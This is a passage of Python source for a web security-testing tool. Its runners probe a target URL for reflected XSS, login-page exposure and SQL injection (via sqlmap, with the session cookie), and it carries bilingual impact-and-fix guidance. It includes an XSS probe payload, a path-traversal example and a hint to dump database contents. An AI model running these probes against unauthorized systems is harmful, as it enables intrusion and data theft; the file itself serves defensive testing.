"""
Guided test runners for Prowl (Phase 2).

Each runner takes a target URL (a specific finding's entry point) and actually
performs one attack step, then returns a plain-language verdict. This is the
"click to test this door" half of Prowl: the analysis finds the doors, a runner
tries to open one and explains what happened.

Verdicts:
  present       - the weakness was confirmed
  not_present   - tested and not found
  inconclusive  - ran but could not decide (filtering, rate-limiting, no params)
  unsupported   - no runner wired for this step
  error         - the runner failed to execute
"""

from __future__ import annotations

import base64
import contextvars
import hashlib
import hmac
import json
import re
import shlex
import uuid
from html.parser import HTMLParser
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse, urljoin

import requests

from tools import (which, _run, nuclei_replay, nuclei_tags, msf_search,
                   msf_enabled, modules_for_cve, modules_for_tech, modules_for_service,
                   login_module_for)
import msfrpc
import oob

UA = "Prowl/0.1 (+security-testing)"

# Authenticated testing: an optional auth context (cookie + extra headers) set
# for the duration of one test, so every request a runner makes can reach pages
# that sit behind a login. Carried in a contextvar so individual runners don't
# each have to thread it through.
_AUTH = contextvars.ContextVar("prowl_auth", default={})


def _hdrs(extra=None):
    """Base request headers, plus the session cookie and any extra headers the
    user supplied for authenticated testing."""
    h = {"User-Agent": UA}
    auth = _AUTH.get() or {}
    cookie = auth.get("cookie")
    if cookie:
        h["Cookie"] = cookie
    for k, v in (auth.get("headers") or {}).items():
        if k and v and k.lower() != "cookie":
            h[k] = v
    if extra:
        h.update(extra)
    return h


def _auth_cookie():
    """The raw Cookie value for tools that take it on the command line (sqlmap)."""
    return (_AUTH.get() or {}).get("cookie") or ""


def _sqlmap_auth():
    """sqlmap flags carrying the session cookie, when authenticated testing is on."""
    c = _auth_cookie()
    return [f"--cookie={c}"] if c else []


def _repro(parts):
    """A clean, copy-pasteable command string from an argv list, so the user can
    run the exact same thing Prowl ran and see the result for themselves."""
    return shlex.join(parts)


def _result(verdict, summary, evidence="", **extra):
    out = {"verdict": verdict, "summary": summary, "evidence": evidence}
    out.update(extra)
    return out


def L(lang, en, fr):
    """Pick the English or French variant of a user-facing string."""
    return fr if lang == "fr" else en


def G(lang, kind):
    """Resolve a GUIDANCE entry (impact/fix) in the chosen language."""
    g = GUIDANCE[kind]
    return {
        "severity": g["severity"],
        "impact": L(lang, g["impact"]["en"], g["impact"]["fr"]),
        "fix": L(lang, g["fix"]["en"], g["fix"]["fr"]),
    }


def _redirected_away(resp, base_action):
    """True only when the response landed on a different page than the form itself.

    Compares netloc and path, ignoring the query string, so a GET form (whose
    submitted values live in the URL) is not mistaken for a redirect: every GET
    submission carries a different query, but the path stays the same unless the
    server actually redirected somewhere else.
    """
    if resp is None:
        return False
    rp = urlparse(resp.url)
    bp = urlparse(base_action or "")
    return (rp.netloc, rp.path) != (bp.netloc, bp.path)


# Plain-language guidance attached to a confirmed verdict: what the hole lets an
# attacker do, and how to close it. Keyed by weakness kind, not by runner, so
# several runners can share the same advice.
GUIDANCE = {
    "sqli": {
        "severity": "Critical",
        "impact": {
            "en": ("Anyone can talk straight to the database through this entry point: "
                   "read every account and password, sign in without a valid password, "
                   "or change and delete data."),
            "fr": ("N'importe qui peut parler directement à la base de données par ce point d'entrée : "
                   "lire tous les comptes et mots de passe, se connecter sans mot de passe valide, "
                   "ou modifier et supprimer des données."),
        },
        "fix": {
            "en": ("Use parameterised queries (prepared statements) so a submitted value "
                   "can never change the SQL. Never build the query by pasting the input "
                   "into the string. An ORM or the database driver's binding API does this "
                   "for you."),
            "fr": ("Utilisez des requêtes paramétrées (requêtes préparées) pour qu'une valeur "
                   "soumise ne puisse jamais changer le SQL. Ne construisez jamais la requête en "
                   "collant l'entrée dans la chaîne. Un ORM ou l'API de liaison du pilote de base "
                   "de données le fait pour vous."),
        },
    },
    "xss": {
        "severity": "High",
        "impact": {
            "en": ("An attacker can make a victim's browser run their script through a "
                   "crafted link: steal the session, act as the victim, or deface the page."),
            "fr": ("Un attaquant peut faire exécuter son script par le navigateur d'une victime "
                   "via un lien piégé : voler la session, agir à la place de la victime, ou défigurer la page."),
        },
        "fix": {
            "en": ("HTML-encode user input on output so the browser shows it as text, not "
                   "markup. Add a Content-Security-Policy header as a second layer."),
            "fr": ("Encodez l'entrée utilisateur en HTML à l'affichage pour que le navigateur la "
                   "montre comme du texte, pas du balisage. Ajoutez un en-tête Content-Security-Policy "
                   "comme seconde couche."),
        },
    },
    "xss_precondition": {
        "severity": "Low",
        "impact": {
            "en": ("Not a confirmed hole yet: the input is echoed back unencoded, which is "
                   "the precondition for cross-site scripting. Run the XSS step to confirm."),
            "fr": ("Pas encore une faille confirmée : l'entrée est renvoyée non encodée, ce qui est "
                   "la condition préalable au cross-site scripting. Lancez l'étape XSS pour confirmer."),
        },
        "fix": {
            "en": ("If the XSS step confirms it, HTML-encode this input wherever it is "
                   "printed back into the page."),
            "fr": ("Si l'étape XSS le confirme, encodez cette entrée en HTML partout où elle est "
                   "réaffichée dans la page."),
        },
    },
    "exposure": {
        "severity": "Info",
        "impact": {
            "en": ("Not a flaw on its own: this login/admin page is simply reachable from "
                   "outside, so it is a valid door for the credential attacks below."),
            "fr": ("Pas une faille en soi : cette page de connexion/administration est simplement "
                   "accessible depuis l'extérieur, donc c'est une porte valable pour les attaques "
                   "d'identifiants ci-dessous."),
        },
        "fix": {
            "en": ("Add rate-limiting and multi-factor authentication, and restrict the "
                   "admin area to trusted networks where you can."),
            "fr": ("Ajoutez une limitation de débit et l'authentification multifacteur, et restreignez "
                   "la zone d'administration aux réseaux de confiance quand c'est possible."),
        },
    },
    "default_creds": {
        "severity": "High",
        "impact": {
            "en": ("If a default or guessed pair works, an attacker simply signs in as that "
                   "account, often an administrator, with no exploit at all."),
            "fr": ("Si un couple par défaut ou deviné fonctionne, un attaquant se connecte simplement "
                   "avec ce compte, souvent un administrateur, sans aucune exploitation."),
        },
        "fix": {
            "en": ("Remove or disable every default account, force a strong password on first "
                   "use, and add rate-limiting plus multi-factor authentication on the login."),
            "fr": ("Supprimez ou désactivez tous les comptes par défaut, imposez un mot de passe fort "
                   "dès la première utilisation, et ajoutez une limitation de débit ainsi que "
                   "l'authentification multifacteur sur la connexion."),
        },
    },
    "idor": {
        "severity": "High",
        "impact": {
            "en": ("An attacker can read or change other users' records just by editing an id "
                   "in the URL, with no need to break in at all."),
            "fr": ("Un attaquant peut lire ou modifier les enregistrements d'autres utilisateurs "
                   "simplement en changeant un identifiant dans l'URL, sans avoir à s'introduire."),
        },
        "fix": {
            "en": ("On every request, check that the signed-in user is allowed to see that "
                   "specific record, not just that they are signed in. Unguessable identifiers "
                   "help, but the real fix is the per-record access check."),
            "fr": ("À chaque requête, vérifiez que l'utilisateur connecté a le droit de voir cet "
                   "enregistrement précis, pas seulement qu'il est connecté. Des identifiants "
                   "non devinables aident, mais la vraie correction est le contrôle d'accès par enregistrement."),
        },
    },
    "authz": {
        "severity": "High",
        "impact": {
            "en": ("An attacker with any ordinary account can reach other users' records, or "
                   "pages meant for no one, just by editing an id or a URL: the app checks that "
                   "you are logged in, not that the thing you asked for is yours."),
            "fr": ("Un attaquant avec n'importe quel compte ordinaire peut atteindre les "
                   "enregistrements d'autres utilisateurs, ou des pages réservées, simplement en "
                   "changeant un identifiant ou une URL : l'appli vérifie que vous êtes connecté, "
                   "pas que ce que vous demandez vous appartient."),
        },
        "fix": {
            "en": ("On every request, check that the signed-in user is authorized for that exact "
                   "resource, server-side. Deny by default and compare the record's owner to the "
                   "session, rather than relying on the login alone."),
            "fr": ("À chaque requête, vérifiez côté serveur que l'utilisateur connecté est autorisé "
                   "pour cette ressource précise. Refusez par défaut et comparez le propriétaire de "
                   "l'enregistrement à la session, au lieu de vous fier au seul login."),
        },
    },
    "session": {
        "severity": "Medium",
        "impact": {
            "en": ("A weak session cookie lets an attacker hijack a logged-in session — stealing it through "
                   "XSS when HttpOnly is missing, riding it for CSRF when SameSite is missing, reading it off "
                   "plain HTTP when Secure is missing, or simply guessing a short or predictable token."),
            "fr": ("Un cookie de session faible permet de détourner une session connectée — le voler via XSS si "
                   "HttpOnly manque, l'utiliser en CSRF si SameSite manque, le lire en clair sur HTTP si Secure "
                   "manque, ou tout bonnement deviner un jeton court ou prévisible."),
        },
        "fix": {
            "en": "Set HttpOnly, Secure and SameSite on the session cookie, and issue long, random tokens (128+ bits).",
            "fr": "Mettez HttpOnly, Secure et SameSite sur le cookie de session, et émettez des jetons longs et aléatoires (128 bits et plus).",
        },
    },
    "csrf": {
        "severity": "Medium",
        "impact": {
            "en": ("Without a CSRF defence, an attacker can host a page that silently submits this form using the "
                   "victim's own logged-in session — changing their data, settings or password without consent, "
                   "just by getting them to open a link."),
            "fr": ("Sans défense CSRF, un attaquant peut héberger une page qui soumet silencieusement ce formulaire "
                   "avec la session connectée de la victime — modifiant ses données, ses réglages ou son mot de passe "
                   "sans consentement, rien qu'en lui faisant ouvrir un lien."),
        },
        "fix": {
            "en": "Add a per-session anti-CSRF token to every state-changing form and verify it server-side; set SameSite on the session cookie.",
            "fr": "Ajoutez un jeton anti-CSRF par session à chaque formulaire qui modifie l'état et vérifiez-le côté serveur ; mettez SameSite sur le cookie de session.",
        },
    },
    "cve_general": {
        "severity": "High",
        "impact": {
            "en": ("Running a component with publicly known vulnerabilities hands an attacker ready-made "
                   "exploits — no research needed, just point them at the version you advertise."),
            "fr": ("Faire tourner un composant avec des vulnérabilités publiquement connues offre à un attaquant "
                   "des exploits tout prêts — aucune recherche, il suffit de viser la version que vous affichez."),
        },
        "fix": {
            "en": "Update the affected components to a patched version, and hide version numbers from headers and HTML.",
            "fr": "Mettez à jour les composants concernés vers une version corrigée, et masquez les numéros de version dans les en-têtes et le HTML.",
        },
    },
    "wp_version": {
        "severity": "Low",
        "impact": {
            "en": ("A WordPress version on show tells an attacker exactly which public exploits "
                   "to reach for; an out-of-date core often has ready-made ones."),
            "fr": ("Une version de WordPress affichée indique à un attaquant exactement quels exploits "
                   "publics utiliser ; un cœur obsolète en a souvent de tout prêts."),
        },
        "fix": {
            "en": "Keep WordPress core up to date and hide the version (remove the generator meta tag and readme.html).",
            "fr": "Gardez le cœur de WordPress à jour et masquez la version (retirez la balise meta generator et readme.html).",
        },
    },
    "wp_plugins": {
        "severity": "Medium",
        "impact": {
            "en": ("Plugins and themes are the usual way into a WordPress site. Knowing which ones and "
                   "which versions are installed lets an attacker look up a matching exploit."),
            "fr": ("Les extensions et thèmes sont la porte d'entrée habituelle d'un site WordPress. Savoir "
                   "lesquels et quelles versions sont installés permet à un attaquant de trouver l'exploit correspondant."),
        },
        "fix": {
            "en": "Keep every plugin and theme updated, remove unused ones, and block access to readme/version files.",
            "fr": "Gardez chaque extension et thème à jour, supprimez ceux qui ne servent pas, et bloquez l'accès aux fichiers readme/version.",
        },
    },
    "wp_users": {
        "severity": "Medium",
        "impact": {
            "en": ("Valid usernames are half of a login. Once an attacker has real accounts, a password "
                   "guessing attack on the login page becomes practical."),
            "fr": ("Des noms d'utilisateur valides, c'est la moitié d'un login. Avec de vrais comptes, une "
                   "attaque par devinette de mot de passe sur la page de connexion devient réaliste."),
        },
        "fix": {
            "en": "Block user enumeration: disable the REST users endpoint, stop author-archive redirects, and use login names that differ from display names.",
            "fr": "Bloquez l'énumération : désactivez l'endpoint REST des utilisateurs, stoppez les redirections d'archives d'auteur, et utilisez des identifiants différents des noms affichés.",
        },
    },
    "wp_bruteforce": {
        "severity": "High",
        "impact": {
            "en": ("With no limit on login attempts, an attacker can guess passwords at machine speed "
                   "until one works and take over the site."),
            "fr": ("Sans limite sur les tentatives de connexion, un attaquant peut deviner les mots de passe "
                   "à la vitesse d'une machine jusqu'à en trouver un, et prendre le contrôle du site."),
        },
        "fix": {
            "en": "Rate-limit and lock the login page, require strong passwords, and add two-factor or a login firewall plugin.",
            "fr": "Limitez et verrouillez la page de connexion, imposez des mots de passe forts, et ajoutez une double authentification ou un pare-feu de connexion.",
        },
    },
    "upload": {
        "severity": "High",
        "impact": {
            "en": ("If the server stores an uploaded script and lets it run, an attacker uploads "
                   "a web shell and runs their own commands on the server: full remote code execution."),
            "fr": ("Si le serveur stocke un script envoyé et le laisse s'exécuter, un attaquant dépose "
                   "un web shell et lance ses propres commandes sur le serveur : exécution de code à distance complète."),
        },
        "fix": {
            "en": ("Validate uploads server-side: allow only a strict list of extensions and MIME types, "
                   "rename files, store them outside the web root, and never let the upload directory execute code."),
            "fr": ("Validez les envois côté serveur : n'autorisez qu'une liste stricte d'extensions et de types MIME, "
                   "renommez les fichiers, stockez-les hors de la racine web, et n'autorisez jamais l'exécution de code dans le dossier d'envoi."),
        },
    },
    "user_enum": {
        "severity": "Low",
        "impact": {
            "en": ("An attacker can confirm which usernames are valid, then aim password "
                   "guessing only at real accounts instead of wasting tries on dead ones."),
            "fr": ("Un attaquant peut confirmer quels noms d'utilisateur sont valides, puis viser "
                   "ses tentatives de mots de passe uniquement sur les vrais comptes au lieu d'en gaspiller."),
        },
        "fix": {
            "en": ("Return the same message and the same timing whether or not the username "
                   "exists (a single 'invalid username or password'), and add rate-limiting."),
            "fr": ("Renvoyez le même message et le même temps de réponse que le nom d'utilisateur "
                   "existe ou non (un seul « nom d'utilisateur ou mot de passe invalide »), et ajoutez "
                   "une limitation de débit."),
        },
    },
    "brute_force": {
        "severity": "Medium",
        "impact": {
            "en": ("With no lockout or rate-limit, an attacker can keep guessing passwords at "
                   "machine speed until one works."),
            "fr": ("Sans verrouillage ni limitation de débit, un attaquant peut continuer à deviner "
                   "des mots de passe à la vitesse d'une machine jusqu'à ce qu'un fonctionne."),
        },
        "fix": {
            "en": ("Lock or slow an account after a few failed attempts, rate-limit per IP and "
                   "per account, and require multi-factor authentication."),
            "fr": ("Verrouillez ou ralentissez un compte après quelques échecs, limitez le débit par IP "
                   "et par compte, et exigez l'authentification multifacteur."),
        },
    },
    "cmdi": {
        "severity": "Critical",
        "impact": {
            "en": ("An attacker can run operating-system commands on the server through this input: "
                   "read or change any file, pivot into the internal network, or take over the machine."),
            "fr": ("Un attaquant peut exécuter des commandes système sur le serveur via cette entrée : "
                   "lire ou modifier n'importe quel fichier, rebondir dans le réseau interne, ou prendre "
                   "le contrôle de la machine."),
        },
        "fix": {
            "en": ("Never pass user input to a shell. Call programs directly with an argument array "
                   "(no shell), validate against a strict allow-list, and strip shell metacharacters."),
            "fr": ("Ne passez jamais l'entrée utilisateur à un shell. Appelez les programmes directement "
                   "avec un tableau d'arguments (sans shell), validez contre une liste blanche stricte, "
                   "et retirez les métacaractères du shell."),
        },
    },
    "lfi": {
        "severity": "High",
        "impact": {
            "en": ("An attacker can read files outside the web root by walking the path "
                   "(../../etc/passwd): source code, configuration, credentials — and in some setups "
                   "include and execute files."),
            "fr": ("Un attaquant peut lire des fichiers hors de la racine web en remontant le chemin "
                   "(../../etc/passwd) : code source, configuration, identifiants — et selon la "
                   "configuration, inclure et exécuter des fichiers."),
        },
        "fix": {
            "en": ("Never build a file path from user input. Map requests to a fixed allow-list of "
                   "files, reject any path containing '..' or an absolute path, and resolve then verify "
                   "the final path stays inside the intended directory."),
            "fr": ("Ne construisez jamais un chemin de fichier à partir de l'entrée utilisateur. Associez "
                   "les requêtes à une liste blanche fixe de fichiers, rejetez tout chemin contenant "
                   "« .. » ou absolu, et résolvez puis vérifiez que le chemin final reste dans le dossier prévu."),
        },
    },
    "ssti": {
        "severity": "Critical",
        "impact": {
            "en": ("The input is evaluated by the server's template engine, so an attacker can run "
                   "template code and usually full server-side code: read data, execute commands, "
                   "take over the server."),
            "fr": ("L'entrée est évaluée par le moteur de templates du serveur, donc un attaquant peut "
                   "exécuter du code de template et généralement du code côté serveur complet : lire des "
                   "données, exécuter des commandes, prendre le contrôle du serveur."),
        },
        "fix": {
            "en": ("Never put user input into a template that is then evaluated. Pass it as data to a "
                   "pre-compiled template, use a sandboxed or logic-less engine, and escape on output."),
            "fr": ("Ne mettez jamais l'entrée utilisateur dans un template ensuite évalué. Passez-la "
                   "comme donnée à un template pré-compilé, utilisez un moteur sans logique ou en bac à "
                   "sable, et échappez à l'affichage."),
        },
    },
    "open_redirect": {
        "severity": "Medium",
        "impact": {
            "en": ("The site redirects to a URL taken from the input, so an attacker can send a link on "
                   "the real domain that lands the victim on a site they control — used for phishing and "
                   "to steal OAuth tokens."),
            "fr": ("Le site redirige vers une URL prise dans l'entrée, donc un attaquant peut envoyer un "
                   "lien sur le vrai domaine qui amène la victime sur un site qu'il contrôle — utilisé "
                   "pour le phishing et pour voler des jetons OAuth."),
        },
        "fix": {
            "en": ("Don't redirect to a raw user-supplied URL. Redirect only to an allow-list of paths, "
                   "or to relative paths on your own domain, and reject absolute or protocol-relative targets."),
            "fr": ("Ne redirigez pas vers une URL brute fournie par l'utilisateur. Redirigez uniquement "
                   "vers une liste blanche de chemins, ou vers des chemins relatifs sur votre propre "
                   "domaine, et rejetez les cibles absolues ou relatives au protocole."),
        },
    },
    "cors": {
        "severity": "Medium",
        "impact": {
            "en": ("The server lets other websites read its responses from a victim's browser. Any page "
                   "the victim visits can call this site and read back what comes — data meant to stay "
                   "on this origin leaks across the web."),
            "fr": ("Le serveur laisse d'autres sites lire ses réponses depuis le navigateur d'une victime. "
                   "N'importe quelle page que la victime visite peut appeler ce site et relire ce qui revient "
                   "— des données censées rester sur cette origine fuient sur le web."),
        },
        "fix": {
            "en": ("Don't reflect the request Origin. Allow cross-origin reads only for an explicit "
                   "allow-list of trusted origins, and never combine a wildcard or reflected origin "
                   "with Access-Control-Allow-Credentials."),
            "fr": ("Ne reflétez pas l'Origin de la requête. N'autorisez les lectures cross-origin que pour "
                   "une liste blanche explicite d'origines de confiance, et ne combinez jamais une origine "
                   "joker ou reflétée avec Access-Control-Allow-Credentials."),
        },
    },
    "cors_creds": {
        "severity": "High",
        "impact": {
            "en": ("The server reflects any origin AND allows credentials, so a malicious site can make "
                   "the victim's browser send its session cookie and read the authenticated response — "
                   "full account data exposed cross-origin."),
            "fr": ("Le serveur reflète n'importe quelle origine ET autorise les identifiants, donc un site "
                   "malveillant peut faire envoyer le cookie de session de la victime par son navigateur et "
                   "lire la réponse authentifiée — toutes les données du compte exposées cross-origin."),
        },
        "fix": {
            "en": ("Never reflect the Origin while Access-Control-Allow-Credentials is true. Use a strict "
                   "allow-list of trusted origins, and return credentials only to those."),
            "fr": ("Ne reflétez jamais l'Origin tant qu'Access-Control-Allow-Credentials est vrai. Utilisez "
                   "une liste blanche stricte d'origines de confiance, et ne renvoyez d'identifiants qu'à celles-ci."),
        },
    },
    "jwt": {
        "severity": "Critical",
        "impact": {
            "en": ("The token that proves who you are can be forged: an attacker mints a token for any "
                   "user — including an administrator — and the server trusts it. Full account takeover "
                   "with no password."),
            "fr": ("Le jeton qui prouve votre identité peut être forgé : un attaquant fabrique un jeton "
                   "pour n'importe quel utilisateur — administrateur compris — et le serveur lui fait "
                   "confiance. Prise de contrôle totale du compte sans mot de passe."),
        },
        "fix": {
            "en": ("Sign tokens with a long random secret (or asymmetric keys), reject the 'none' "
                   "algorithm and pin the expected algorithm server-side, and rotate the key."),
            "fr": ("Signez les jetons avec un secret long et aléatoire (ou des clés asymétriques), rejetez "
                   "l'algorithme « none » et imposez l'algorithme attendu côté serveur, et faites tourner la clé."),
        },
    },
    "ssrf": {
        "severity": "High",
        "impact": {
            "en": ("The server can be made to fetch URLs an attacker chooses. From the server's position "
                   "that reaches internal services and cloud metadata endpoints a browser never could — "
                   "a common path to credentials and to the internal network."),
            "fr": ("On peut forcer le serveur à aller chercher des URL choisies par l'attaquant. Depuis la "
                   "position du serveur, cela atteint des services internes et des endpoints de métadonnées "
                   "cloud qu'un navigateur ne peut pas joindre — un chemin classique vers des identifiants et "
                   "le réseau interne."),
        },
        "fix": {
            "en": ("Do not fetch user-supplied URLs. If you must, allow-list the exact hosts and schemes, "
                   "resolve and pin the IP, block private and link-local ranges, and never follow redirects."),
            "fr": ("Ne récupérez pas d'URL fournies par l'utilisateur. Si c'est indispensable, autorisez une "
                   "liste blanche d'hôtes et de schémas précis, résolvez et figez l'IP, bloquez les plages "
                   "privées et link-local, et ne suivez jamais les redirections."),
        },
    },
    "xxe": {
        "severity": "High",
        "impact": {
            "en": ("The XML parser resolves external entities, so a submitted document can make the server "
                   "read local files or call out to internal URLs. It leads to file disclosure and to SSRF "
                   "from inside the application."),
            "fr": ("Le parseur XML résout les entités externes : un document soumis peut donc forcer le "
                   "serveur à lire des fichiers locaux ou à appeler des URL internes. Cela mène à la fuite de "
                   "fichiers et à du SSRF depuis l'intérieur de l'application."),
        },
        "fix": {
            "en": ("Disable external entities and DTD processing in the XML parser (the secure default of "
                   "most libraries). Prefer a format without this surface, such as JSON, where possible."),
            "fr": ("Désactivez les entités externes et le traitement des DTD dans le parseur XML (le réglage "
                   "sûr par défaut de la plupart des bibliothèques). Préférez un format sans cette surface, "
                   "comme JSON, quand c'est possible."),
        },
    },
}


# ---- reflection check (reflected-XSS precondition) ----

def reflection_check(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    p = urlparse(url)
    params = parse_qs(p.query)
    if not params:
        return _result("inconclusive", L(lang, "This URL has no query parameters to test.",
                                         "Cette URL n'a aucun paramètre de requête à tester."))
    marker = "prowl" + uuid.uuid4().hex[:8]
    reflected, hit_url = [], None
    for name in params:
        probe = {k: v[:] for k, v in params.items()}
        probe[name] = [marker]
        test_url = urlunparse(p._replace(query=urlencode(probe, doseq=True)))
        try:
            r = requests.get(test_url, timeout=15, headers=_hdrs())
        except requests.RequestException:
            continue
        if marker in r.text:
            reflected.append(name)
            if hit_url is None:
                hit_url = test_url
    if reflected:
        fields = ", ".join(reflected)
        return _result(
            "present",
            L(lang,
              f"The value of {fields} comes back unencoded in the page. "
              "That is the precondition for reflected cross-site scripting; the next step is to try an actual script payload.",
              f"La valeur de {fields} revient non encodée dans la page. "
              "C'est la condition préalable au cross-site scripting réfléchi ; l'étape suivante est d'essayer un vrai payload script."),
            f"Injected marker {marker} was echoed in the response for: {fields}.",
            reproduce=_repro(["curl", hit_url]),
            explain=L(lang,
                      f"Prowl put a unique marker ({marker}) in the parameter and found it echoed back "
                      "verbatim in the page. Whatever a page echoes unencoded, a browser will also run if it is a script.",
                      f"Prowl a mis un marqueur unique ({marker}) dans le paramètre et l'a retrouvé renvoyé "
                      "tel quel dans la page. Tout ce qu'une page renvoie non encodé, un navigateur l'exécutera aussi si c'est un script."),
            **G(lang, "xss_precondition"),
        )
    return _result(
        "not_present",
        L(lang,
          "None of the parameters were reflected unencoded, so reflected XSS through them is unlikely here.",
          "Aucun des paramètres n'a été renvoyé non encodé, donc un XSS réfléchi par ces paramètres est peu probable ici."),
        f"Marker {marker} did not appear in any response.",
    )


# ---- reflected XSS probe ----

def xss_param(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    p = urlparse(url)
    params = parse_qs(p.query)
    if not params:
        return _result("inconclusive", L(lang, "This URL has no query parameters to test.",
                                         "Cette URL n'a aucun paramètre de requête à tester."))
    token = "prowl" + uuid.uuid4().hex[:6]
    payload = f'"><{token}>'
    unencoded, encoded, hit_url = [], [], None
    for name in params:
        probe = {k: v[:] for k, v in params.items()}
        probe[name] = [payload]
        test_url = urlunparse(p._replace(query=urlencode(probe, doseq=True)))
        try:
            r = requests.get(test_url, timeout=15, headers=_hdrs())
        except requests.RequestException:
            continue
        if f"<{token}>" in r.text:
            unencoded.append(name)
            if hit_url is None:
                hit_url = test_url
        elif f"&lt;{token}&gt;" in r.text or token in r.text:
            encoded.append(name)
    if unencoded:
        fields = ", ".join(unencoded)
        return _result(
            "present",
            L(lang,
              f"A script-like payload injected into {fields} comes back in the page with its tags intact. "
              "That is a strong sign of cross-site scripting: the input is not being escaped.",
              f"Un payload de type script injecté dans {fields} revient dans la page avec ses balises intactes. "
              "C'est un signe fort de cross-site scripting : l'entrée n'est pas échappée."),
            f"Payload {payload} was reflected unencoded for: {fields}.",
            reproduce=_repro(["curl", hit_url]),
            explain=L(lang,
                      f"Prowl put the payload {payload} in the parameter. The `\"><...>` opens a new HTML tag; "
                      "because it comes back in the page as real tags (not escaped text), a browser would execute "
                      "a script placed the same way.",
                      f"Prowl a mis le payload {payload} dans le paramètre. Le `\"><...>` ouvre une nouvelle balise HTML ; "
                      "comme il revient dans la page sous forme de vraies balises (pas de texte échappé), un navigateur "
                      "exécuterait un script placé de la même façon."),
            **G(lang, "xss"),
        )
    if encoded:
        return _result(
            "not_present",
            L(lang,
              "The payload was reflected but safely encoded, so the page escapes its output here. XSS is unlikely through these parameters.",
              "Le payload a été renvoyé mais encodé correctement, donc la page échappe sa sortie ici. Un XSS par ces paramètres est peu probable."),
            f"Marker {token} appeared only in encoded form.",
        )
    return _result(
        "not_present",
        L(lang,
          "The payload was not reflected, so reflected XSS through these parameters is unlikely here.",
          "Le payload n'a pas été renvoyé, donc un XSS réfléchi par ces paramètres est peu probable ici."),
        f"Payload {payload} did not appear in any response.",
    )


# ---- login/admin exposure check ----

def exposure_check(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    try:
        r = requests.get(url, timeout=15, headers=_hdrs(), allow_redirects=True)
    except requests.RequestException as exc:
        return _result("inconclusive", L(lang, "Could not reach the endpoint.",
                                         "Impossible de joindre le point d'entrée."), str(exc))
    code = r.status_code
    if code < 400:
        return _result(
            "present",
            L(lang,
              f"The login/admin page is reachable from outside (HTTP {code}). It is a valid entry point for the "
              "credential attacks below; the key defenses to check next are rate-limiting and multi-factor authentication.",
              f"La page de connexion/administration est accessible depuis l'extérieur (HTTP {code}). C'est un point "
              "d'entrée valable pour les attaques d'identifiants ci-dessous ; les défenses clés à vérifier ensuite sont "
              "la limitation de débit et l'authentification multifacteur."),
            f"GET {url} -> {code}, final URL {r.url}",
            **G(lang, "exposure"),
        )
    return _result(
        "not_present",
        L(lang,
          f"The endpoint is not openly reachable (HTTP {code}); it may be protected, restricted or moved.",
          f"Le point d'entrée n'est pas librement accessible (HTTP {code}) ; il est peut-être protégé, restreint ou déplacé."),
        f"GET {url} -> {code}",
    )


# ---- SQL injection via sqlmap ----

def sqli_param(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    if not which("sqlmap"):
        return _result("inconclusive", L(lang, "sqlmap is not installed in this engine.",
                                         "sqlmap n'est pas installé dans ce moteur."))
    level = (probe or {}).get("_level", 2)
    code, out, err = _run(
        ["sqlmap", "-u", url, "--batch", f"--level={level}", f"--risk={_risk(level)}", "--smart",
         "--technique=BEU", "--disable-coloring", "--flush-session",
         "--timeout=10", "--retries=1"] + _sqlmap_auth(),
        timeout=240,
    )
    text = (out or "") + "\n" + (err or "")
    excerpt = _excerpt(text)
    if re.search(r"is vulnerable|appears to be injectable|identified the following injection point", text, re.I):
        return _result(
            "present",
            L(lang,
              "sqlmap found a SQL injection point: the parameter reaches the database unsafely. "
              "This is a confirmed, high-impact finding, verify and fix it.",
              "sqlmap a trouvé un point d'injection SQL : le paramètre atteint la base de données de façon non sécurisée. "
              "C'est un résultat confirmé à fort impact, à vérifier et corriger."),
            excerpt,
            reproduce=_repro(["sqlmap", "-u", url, f"--level={level}", f"--risk={_risk(level)}",
                              "--technique=BEU", "--batch"]),
            explain=L(lang,
                      "sqlmap slips SQL-breaking strings into each URL parameter and watches how the page "
                      "reacts. A reaction only the database could produce is what confirms the injection; "
                      "add --dbs or --dump to the same command to read data out.",
                      "sqlmap glisse des chaînes qui cassent le SQL dans chaque paramètre d'URL et observe comment "
                      "la page réagit. Une réaction que seule la base de données pourrait produire confirme l'injection ; "
                      "ajoutez --dbs ou --dump à la même commande pour extraire des données."),
            **G(lang, "sqli"),
        )
    if re.search(r"do not(?: seem to)? (?:appear to )?be injectable|all tested parameters.*not.*injectable", text, re.I):
        return _result(
            "not_present",
            L(lang, "sqlmap tested the parameters and did not find SQL injection here.",
              "sqlmap a testé les paramètres et n'a pas trouvé d'injection SQL ici."),
            excerpt,
        )
    return _result(
        "inconclusive",
        L(lang, "sqlmap ran but could not decide. The target may filter or rate-limit the probes.",
          "sqlmap s'est exécuté mais n'a pas pu trancher. La cible filtre peut-être ou limite le débit des sondes."),
        excerpt,
    )


# ---- SQL injection on a form's fields via sqlmap ----

SUBMIT_HINT = re.compile(r"submit|button", re.I)

# Map the user-chosen depth to sqlmap level and risk. Risk 3 unlocks OR-based
# payloads (needed for auth-bypass style forms) but is aggressive, so it is reserved
# for the deeper settings the user opts into.
_RISK_FOR_LEVEL = {1: 1, 2: 1, 3: 2, 4: 3, 5: 3}


def _risk(level):
    return _RISK_FOR_LEVEL.get(int(level), 2)


def form_sqli(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    if not which("sqlmap"):
        return _result("inconclusive", L(lang, "sqlmap is not installed in this engine.",
                                         "sqlmap n'est pas installé dans ce moteur."))
    probe = probe or {}
    action = probe.get("action") or probe.get("page")
    if not action or not str(action).startswith("http"):
        return _result("error", L(lang, "No action URL for this form.",
                                   "Pas d'URL d'action pour ce formulaire."))
    method = (probe.get("method") or "get").lower()
    fields = probe.get("fields") or []
    level = probe.get("_level", 2)

    # Build a concrete submission: keep every field present (so routers like `page`
    # and the submit button still make the query run), give each a benign value, and
    # tell sqlmap to inject only the real input fields, not the router or the button.
    pa = urlparse(action)
    data = {k: (v[0] if v else "1") for k, v in parse_qs(pa.query).items()}
    for f in fields:
        data.setdefault(f, "1")
    base = urlunparse(pa._replace(query=""))

    testable = [f for f in fields if not SUBMIT_HINT.search(f) and f.lower() != "page"]
    if not testable:
        testable = [f for f in fields if not SUBMIT_HINT.search(f)]
    if not testable:
        return _result("inconclusive", L(lang, "This form has no input field to test (only buttons).",
                                         "Ce formulaire n'a aucun champ de saisie à tester (que des boutons)."))

    cmd = ["sqlmap", "--batch", f"--level={level}", f"--risk={_risk(level)}", "--technique=BEU",
